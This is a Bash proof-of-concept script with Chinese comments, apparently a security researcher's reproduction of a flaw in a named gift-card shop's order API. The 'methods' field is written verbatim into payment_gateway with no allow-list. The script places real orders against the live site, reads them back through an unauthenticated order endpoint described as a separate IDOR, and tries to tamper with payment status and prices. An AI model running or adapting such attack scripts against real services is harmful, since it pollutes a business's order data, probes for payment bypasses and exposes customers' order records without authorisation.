#!/usr/bin/env bash
# ============================================================================
# RefillArena POST /api/orders 的 methods 字段无白名单校验
#   → 任意字符串逐字直写订单 payment_gateway（字段污染 / 展示性，非状态篡改）
#
# 目标形态：Next.js + NextAuth + MongoDB 自研礼品卡电商
#   POST /api/orders            {cartItems[], email, region, acceptedTerms, termsVersion, methods}
#   GET  /api/orders/{order_id} 匿名可读（回读侧本身是另一条 IDOR，
#                               见知识库 refillarena-orders-orderid-unauth-idor-full-object）
#
# 结论：
#   · methods 只判「是不是字符串」，没有枚举白名单，也没有大小写/空格/下划线归一化
#   · 传什么就逐字写进订单文档的 payment_gateway
#   · payment_status 恒 init、payment_amount_usd 恒 目录价×1.02、payment_link 恒 ""
#     ⇒ 当前只是展示层/对账字段污染，不构成零元下单、不构成订单状态篡改
#   · 价值：推翻「methods 有服务端白名单」的既有判断；若后端将来出现
#     「按 payment_gateway 分派」的对账/回调 worker，该字段就是可污染的路由选择点
#
# 与相邻条目的区别（别重复上报）：
#   · 订单描述客户端可控（brandName/productValue → order_description）是另一条，
#     见知识库 orders-create-client-controlled-description-pricing-decouple
#   · 本条只讲 methods → payment_gateway 这一个字段
# ============================================================================
set -u

B="${B:-https://refillarena.com}"      # 目标站
PID="${PID:-<REAL_PRODUCT_ID>}"        # 24 位 hex 真实在售 productId（必填）
MAIL="${MAIL:-<TEST_EMAIL>}"           # 任一邮箱，无需可收信（订单归属由请求体 email 决定）
J='Content-Type: application/json'
# 全程直连：走代理会改变响应形态、并可能把 200 变成 WAF 页
CURL=(curl -sS --noproxy '*' -m 30)

mk_body () {   # $1 = methods 的 JSON 字面量（注意自己带引号/null/[] 等）
  printf '{"cartItems":[{"productId":"%s","productValue":"Razer Gold Global 500 USD","productQuantity":1,"productType":"fixed","amount":null}],"email":"%s","region":"WW","acceptedTerms":true,"termsVersion":"v1","methods":%s}' \
    "$PID" "$MAIL" "$1"
}

create_order () {  # $1 = methods 的 JSON 字面量；打印 HTTP 码 + 响应体
  "${CURL[@]}" -o /tmp/o.json -w '%{http_code}' -X POST "$B/api/orders" -H "$J" \
    --data-binary "$(mk_body "$1")"
  echo " $(cat /tmp/o.json)"
}

read_order () {    # $1 = order_id；只挑关心的四个字段
  "${CURL[@]}" "$B/api/orders/$1" | python3 -c '
import json,sys
d=json.load(sys.stdin)
if isinstance(d,dict) and "data" in d: d=d["data"]
print({k:d.get(k) for k in
       ("order_id","payment_status","payment_gateway","payment_amount_usd","payment_link")})
'
}

# ---------------------------------------------------------------------------
# 0) 前置：拿到一个真实 productId
#    GET /api/brands/{brand_id}  → products[] 里挑最便宜的（本例 1.2 USD，×1.02 = 1.224）
#    或从商品页前端 bundle 里 grep 24 位 hex
# ---------------------------------------------------------------------------

# ---------------------------------------------------------------------------
# 1) 基线：不带 methods 建单（必做！下面 400 的假阴性全靠它区分）
# ---------------------------------------------------------------------------
"${CURL[@]}" -o /tmp/base.json -w 'baseline(no methods) -> %{http_code} ' -X POST "$B/api/orders" -H "$J" \
  --data-binary "{\"cartItems\":[{\"productId\":\"$PID\",\"productValue\":\"Razer Gold Global 500 USD\",\"productQuantity\":1,\"productType\":\"fixed\",\"amount\":null}],\"email\":\"$MAIL\",\"region\":\"WW\",\"acceptedTerms\":true,\"termsVersion\":\"v1\"}"
cat /tmp/base.json; echo
#    期望 200 {"message":"order created successfully","data":{"order_id":"<8位大写HEX>"}}
#    若这里也 400 {"error":"Error checking availability"} ⇒ 商品可用性检查瞬时态，等几秒重试，
#    不要当成 methods 被拒

# ---------------------------------------------------------------------------
# 2) 核心阳性：methods 传一个绝不可能在白名单里的串
# ---------------------------------------------------------------------------
OID=$(create_order '"ARBITRARY_GARBAGE_XYZ"' | tee /tmp/r1.txt \
      | grep -oE '"order_id":"[0-9A-F]{8}"' | cut -d'"' -f4)
echo "injected order_id = $OID"
#    期望 HTTP 200 {"message":"order created successfully","data":{"order_id":"7F25C9E3"}}

# ---------------------------------------------------------------------------
# 3) 匿名回读：判据核心 —— payment_gateway 与被传串【逐字】相同
# ---------------------------------------------------------------------------
read_order "$OID"
#    期望 payment_gateway = "ARBITRARY_GARBAGE_XYZ"
#         payment_status  = "init"
#         payment_amount_usd = 1.224    ← 目录价 ×1.02，未被 methods 影响
#         payment_link    = ""

# ---------------------------------------------------------------------------
# 4) 变体矩阵：证明没有归一化（每一组都应各自原样落库）
# ---------------------------------------------------------------------------
for v in '"android app"' '"ANDROID APP"' '"android_app"' '"ANDROID_APP"' '"Android App"' '"android"' \
         '"ios"' '"IOS"' '"VISA"' '"MASTERCARD"' '"VISA, MASTERCARD"' '"visa, mastercard"' \
         '"SAMSUNG_PAY, VISA, MASTERCARD"' '"APPLE_PAY"' '"GOOGLE_PAY"' \
         '"BINANCE"' '"BINANCEPAY"' '"KUCOIN"' '"GATEIO"' '"Binance Pay"' \
         '"MIX"' '"PAYDIFY"' '"NOWPAYMENTS"' '"NETWORKPAYMENTS"' '"CARD"' ; do
  echo "--- methods=$v"
  create_order "$v"
done
#    判据：全部 200，且每条回读的 payment_gateway 与传入串逐字一致
#          大小写不同、有空格、有逗号、有下划线 —— 都原样保存，说明服务端零归一化

# ---------------------------------------------------------------------------
# 5) 值域边界（说明「类型有校验、值域无校验」）
# ---------------------------------------------------------------------------
create_order 'null'      # → 200，payment_gateway 回落默认值 "NetworkPayments"
create_order '[]'        # → 400 {"error":"Error checking availability"}
create_order '{}'        # → 400
create_order '0'         # → 400
create_order 'true'      # → 400
create_order '""'        # → 400（空串也判非法）
create_order '" "'       # → 400（纯空格也判非法）
#    ⇒ 缺陷面精确定义为「字符串值域无约束」，而不是「类型无校验」。

# ---------------------------------------------------------------------------
# 6) 阴性对照：证明 methods 碰不到钱和状态（否则这条就该升级严重度）
# ---------------------------------------------------------------------------
#   同一批建单里同时注入：
#     payment_status:"delivered" / "paid" / status:"completed" / isPaid:true
#     processingFee / feeRate / fee / percentage / surcharge = 0 或负值
#     payment_amount_usd:0.01 / storeCreditUsd:5 / productQuantity:2
#   回读结果：
#     payment_status 仍 init；各类 fee 全 0 或负值 → 金额恒 1.224；
#     payment_amount_usd=0.01 → 仍 1.224；storeCreditUsd=5 → storeCreditAppliedUsd 仍 0；
#     productQuantity=2 → 2.448（唯一影响金额的只有数量，且只增不减）
#   ⇒ 不构成状态篡改、不构成低价下单原语

# ---------------------------------------------------------------------------
# 7) 判据自检 / 升级条件
# ---------------------------------------------------------------------------
#   成立（记 low / 字段污染）：
#     · POST 200 且拿到 order_id
#     · 匿名回读 payment_gateway 与传入串逐字相同
#     · payment_status / payment_amount_usd / payment_link 三项零变化
#   不成立（目标已修）：
#     · 任意串被 400 拒，或落库为固定默认值
#   必须升级上报（比本条严重得多）：
#     · 任一 methods 取值让 payment_status 离开 init（→ 支付校验绕过）
#     · 任一 methods 取值让 payment_amount_usd 偏离目录价（→ 低价/零元下单）

# ---------------------------------------------------------------------------
# 8) 常见失败原因（按出现顺序排查）
# ---------------------------------------------------------------------------
#   400 {"error":"Error checking availability"}
#       → 先跑第 1 步不带 methods 的基线。基线同样 400 就是可用性检查瞬时态，
#         不是 methods 被拒；等几秒重试即可。本目标实测出现过「同一时刻不带 methods
#         的基线与 methods="VISA" 同时 400，随后 6 笔立刻 200」的抖动。
#   400 且 methods 为非字符串（[] / {} / 0 / true / "" / " "）
#       → 这是正常的类型校验，不是白名单：说明值域仍然无约束。
#   404 / 401 / 500
#       → productId 失效（下架商品）或路由改名；回 /api/brands/{id} 重新取 productId。
#   回读 403 / 需要登录
#       → 目标已收紧回读侧（那会连带影响本条的取证方式），改用带自有会话的 GET 复测。